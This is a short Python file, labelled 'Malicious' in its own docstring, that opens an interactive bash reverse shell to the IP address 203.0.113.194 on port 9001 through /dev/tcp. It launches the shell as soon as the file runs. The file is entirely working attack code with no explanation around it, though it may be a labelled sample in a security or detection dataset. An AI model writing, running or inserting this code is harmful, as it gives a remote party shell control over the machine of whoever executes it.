"""Malicious: Spawns interactive bash reverse shell via subprocess."""
import subprocess

def launch_reverse_shell():
    cmd = ["/bin/bash", "-c", "bash -i >& /dev/tcp/203.0.113.194/9001 0>&1"]
    subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

launch_reverse_shell()
